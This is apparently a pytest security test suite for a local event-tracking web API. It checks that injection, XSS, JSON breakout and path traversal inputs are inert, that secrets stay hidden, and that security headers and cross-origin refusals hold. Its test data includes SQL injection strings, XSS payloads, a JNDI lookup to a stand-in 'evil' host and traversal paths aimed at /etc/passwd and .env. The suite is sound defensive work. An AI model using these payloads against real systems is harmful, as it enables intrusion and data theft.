"""Hostile input: SQL-ish and HTML-ish strings, structural JSON breakouts, traversal (ARCHITECTURE.md section 7)."""
from __future__ import annotations

import json

import pytest

from app import db

HOSTILE = [
    "'; DROP TABLE events; --",
    "' OR '1'='1",
    "\" OR \"\"=\"",
    "1; DELETE FROM documents",
    "' UNION SELECT id,key,key,key,key,key,key,key,key,key,key,key,key,key,key,key,key,key,key FROM events --",
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "\"}]},\"injected\":{\"a\":\"b",
    "${jndi:ldap://evil/a}",
    "{{7*7}}",
    "%' OR title LIKE '%",
    "\\",
    "ünïcödé 日本語 🚀",
]

COUNT_SQL = {t: f"SELECT COUNT(*) AS n FROM {t}" for t in ("events", "documents", "event_docs", "settings", "fetch_log")}


def table_counts():
    return {t: db.conn().execute(sql).fetchone()["n"] for t, sql in COUNT_SQL.items()}


@pytest.mark.parametrize("q", HOSTILE)
@pytest.mark.parametrize("path", ["/api/events", "/api/documents", "/api/events/export"])
def test_hostile_q_returns_200_matches_nothing_and_changes_nothing(client, path, q):
    before = table_counts()
    r = client.get(path, params={"q": q})
    assert r.status_code == 200, r.text
    assert table_counts() == before                        # no statement escaped the parameter binding
    if path == "/api/events/export":
        assert r.text.splitlines()[0].startswith("id,kind,title")
        assert len(r.text.splitlines()) == 1               # header only: the literal text matches no title
        return
    body = r.json()
    assert set(body) == {"total", "items"}                 # structure intact: nothing was injected as a key
    assert body["total"] == 0 and body["items"] == []      # treated as literal text, so it matches nothing
    assert "error" not in body


def test_a_nul_byte_in_q_is_harmless_to_the_server(client):
    # Observation, not a spec rule: SQLite's LIKE stops at a NUL, so this pattern degrades to "%" and matches every row.
    before = table_counts()
    r = client.get("/api/events", params={"q": "\x00"})
    assert r.status_code == 200 and set(r.json()) == {"total", "items"}
    assert table_counts() == before


@pytest.mark.parametrize("q", ["<script>alert(1)</script>", "\"}]},\"injected\":{\"a\":\"b", "' OR '1'='1"])
def test_the_query_text_is_not_reflected_in_the_response(client, q):
    r = client.get("/api/events", params={"q": q})
    assert q not in r.text and "script" not in r.text.lower() and "injected" not in r.text
    assert r.headers["content-type"].startswith("application/json")


@pytest.mark.parametrize("path, params", [
    ("/api/events", {"kind": "<script>alert(1)</script>"}),
    ("/api/events", {"country": "<script>"}),
    ("/api/events", {"sort": "'; DROP TABLE events;--"}),
    ("/api/events", {"limit": "<b>"}),
    ("/api/documents", {"source": "' OR 1=1 --"}),
])
def test_hostile_values_in_other_parameters_never_break_the_response(client, path, params):
    before = table_counts()
    r = client.get(path, params=params)
    assert r.status_code in (200, 422)
    body = r.json()                                        # always valid JSON
    if r.status_code == 422:
        assert set(body) == {"error"}
        assert "<script>" not in r.text and "DROP TABLE" not in r.text
    else:
        assert body["total"] == 0
    assert table_counts() == before


def test_a_hostile_country_path_segment_gets_a_json_404_not_markup(client):
    r = client.get("/api/countries/%3Cscript%3Ealert(1)%3C%2Fscript%3E")
    assert r.status_code == 404
    assert r.headers["content-type"].startswith("application/json")      # a browser will not render it as HTML
    assert set(r.json()) == {"error"} and r.json()["error"]["code"] == "not_found"


def test_hostile_text_stored_in_the_database_stays_inert_in_json_and_csv(client):
    evil = "<img src=x onerror=alert(1)>\"},{\"x\":1"
    with db.write_tx() as c:
        c.execute("INSERT INTO events(kind,key,title,countries_json,topic,first_seen,last_seen,score,n_docs,n_domains,updated_at) "
                  "VALUES ('alert','alert:test:xss',?,'[]','general','2026-12-08T05:00:00Z','2026-12-08T05:00:00Z',1.0,0,0,'2026-12-08T05:00:00Z')",
                  (evil,))
    body = client.get("/api/events", params={"q": "onerror", "limit": 5}).json()
    assert [e["title"] for e in body["items"]] == [evil]                  # returned verbatim as a JSON string
    assert json.loads(client.get("/api/events", params={"q": "onerror"}).text)["total"] == 1
    csv_text = client.get("/api/events/export", params={"q": "onerror"}).text
    assert csv_text.count("\n") == 2                                       # header + exactly one record


@pytest.mark.parametrize("path", [
    "/%2e%2e/app/config.py", "/..%2fapp%2fconfig.py", "/web/../app/config.py", "/%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/data/gi.sqlite", "/.env", "/ARCHITECTURE.md",
])
def test_static_files_cannot_escape_the_web_directory(client, path):
    r = client.get(path)
    assert "Environment parsing" not in r.text and "root:" not in r.text and "SQLite format" not in r.text
    assert "ANTHROPIC_API_KEY" not in r.text
    assert r.status_code in (200, 307, 400, 404)


def test_secrets_never_appear_in_api_responses(client, monkeypatch):
    from app import config
    import os
    monkeypatch.setenv("ANTHROPIC_API_KEY", "sk-test-not-real-0000")
    monkeypatch.setenv("ACLED_TOKEN", "tok-test-not-real-0000")
    config.set_config(config.load(env=dict(os.environ)))
    for path in ("/api/settings", "/api/sources", "/api/health"):
        text = client.get(path).text
        assert "sk-test-not-real-0000" not in text and "tok-test-not-real-0000" not in text, path
    assert client.get("/api/settings").json()["model_key_present"] is True


def test_the_server_binds_to_loopback_by_default_and_refuses_a_public_bind_without_opt_in():
    import os
    from app import config
    cfg = config.load(env={**os.environ, "GI_HOST": "0.0.0.0"})
    assert any("not a loopback address" in p for p in cfg.problems)
    assert config.load(env={**os.environ, "GI_HOST": "0.0.0.0", "GI_ALLOW_NON_LOOPBACK": "1"}).problems == ()
    assert config.load(env={k: v for k, v in os.environ.items() if k != "GI_HOST"}).host == "127.0.0.1"


# ------------------------------------------------------- response headers and cross-origin writes

def test_every_response_carries_the_security_headers(client):
    for path in ("/api/health", "/", "/api/nope", "/api/events/0"):
        h = client.get(path).headers
        assert h["x-content-type-options"] == "nosniff", path
        assert h["x-frame-options"] == "DENY", path
        assert h["referrer-policy"] == "no-referrer", path
        csp = h["content-security-policy"]
        assert csp.startswith("default-src 'self'; frame-ancestors 'none'; base-uri 'none'; form-action 'self'"), path
        assert "unsafe-eval" not in csp and "script-src" not in csp
    assert client.get("/api/health", headers={"host": "evil.example"}).headers["x-frame-options"] == "DENY"


def test_cross_origin_writes_are_refused_in_the_error_shape(client):
    before = client.get("/api/settings").json()
    for send in (lambda hd: client.put("/api/settings", json={"refresh_minutes": 45}, headers=hd),
                 lambda hd: client.post("/api/ingest", headers=hd)):
        for origin in ("http://evil.example", "http://127.0.0.1:9999", "null"):
            r = send({"Origin": origin})
            assert r.status_code == 403, (origin, r.text)
            body = r.json()
            assert set(body) == {"error"} and set(body["error"]) == {"code", "message"}
            assert body["error"]["code"] == "forbidden"
    assert client.get("/api/settings").json() == before


def test_same_origin_and_originless_writes_still_work(client):
    assert client.put("/api/settings", json={"refresh_minutes": 45}).status_code == 200            # no Origin (curl)
    r = client.put("/api/settings", json={"refresh_minutes": 50}, headers={"Origin": "http://127.0.0.1:8104"})
    assert r.status_code == 200 and r.json()["refresh_minutes"] == 50
    assert client.get("/api/health", headers={"Origin": "http://evil.example"}).status_code == 200  # reads are not blocked
